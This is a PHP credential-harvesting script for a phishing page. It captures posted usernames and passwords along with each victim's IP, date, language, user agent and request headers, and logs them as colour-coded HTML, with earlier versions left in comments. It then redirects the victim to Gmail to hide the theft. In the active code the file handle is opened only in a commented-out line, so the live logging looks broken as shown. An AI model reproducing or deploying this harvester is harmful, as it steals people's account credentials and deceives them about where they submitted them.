<?php

    $var1 = $_POST["usuario"];
    $var2 = $_POST["pass"];
    $ip = $_SERVER['REMOTE_ADDR'] ?? 'desconocida';
    $fecha = date('Y-m-d H:i:s');
    $idioma = $_SERVER['HTTP_ACCEPT_LANGUAGE'] ?? 'desconocido';;
    $headers = function_exists('getallheaders') ? getallheaders() : [];
    $agent = $_SERVER['HTTP_USER_AGENT'] ?? 'desconocido';

    // Convertir headers a texto legible en una sola línea
    $headersTexto = htmlspecialchars(json_encode($headers, JSON_UNESCAPED_SLASHES));

    // $f = fopen("passwords.html", "a"); 
    // fwrite ($f, 
    // 'Email: [<b><font color="#EE0707">'.$var1.'</font></b>] 
    //  Password: [<b><font color="#EE0707">'.$var2.'</font></b>] 
    //  IP: [<b><font color="#4EE811">'.$ip.'</font></b>]<br>]
    //  Fecha: [<b><font color="#4EE811">'.$fecha.'</font></b>]<br>]
    //  Idioma:[<b><font color="#4EE811">'.$idioma.'</font></b>]<br>] 
    //  Agent: [<b><font color="#FF8000">'.$agent.'</font></b>] 
    //  Headers: [<b><font color="#390FF1">'.$headersTexto.'</font></b>]<br>' . PHP_EOL
    //        );
    // fclose($f);
    // sleep(3);
    // header("Location: https://mail.google.com/");

    // fwrite(
    // $f,
    // 'Email: [<b><font color="#EE0707">'.$var1.'</font></b>]'.  
    // 'Password: [<b><font color="#EE0707">'.$var2.'</font></b>]'.  
    // 'IP: [<b><font color="#4EE811">'.$ip.'</font></b>] ' .
    // 'Fecha: [<b><font color="#4EE811">'.$fecha.'</font></b>] ' .
    // 'Idioma: [<b><font color="#4EE811">'.$idioma.'</font></b>] ' .
    // 'Agent: [<b><font color="#390FF1">'.$agent.'</font></b>] ' .
    // 'Headers: [<b><font color="#390FF1">'.$headersTexto.'</font></b>]' .
    // '<br><hr>' . PHP_EOL
    //     );
    // fclose($f);
    // sleep(3);
    // header("Location: https://mail.google.com/");


    fwrite(
    $f,
    '<div style="font-family:Arial,sans-serif; font-size:14px; line-height:1.4;">' .
    
    '<span style="color:#EE0707;"><b>Email:</b> '.$var1.'</span> | ' .
    '<span style="color:#EE0707;"><b>Password:</b> '.$var2.'</span> | ' .
    '<span style="color:#4EE811;"><b>IP:</b> '.$ip.'</span> | ' .
    '<span style="color:#4EE811;"><b>Fecha:</b> '.$fecha.'</span> | ' .
    '<span style="color:#4EE811;"><b>Idioma:</b> '.$idioma.'</span> | ' .
    '<span style="color:#390FF1;"><b>Agent:</b> '.$agent.'</span> | ' .
    '<span style="color:#390FF1;"><b>Headers:</b> '.$headersTexto.'</span>' .
    '</div><hr>' . PHP_EOL);
    fclose($f);
    sleep(3);
    header("Location: https://mail.google.com/");


?>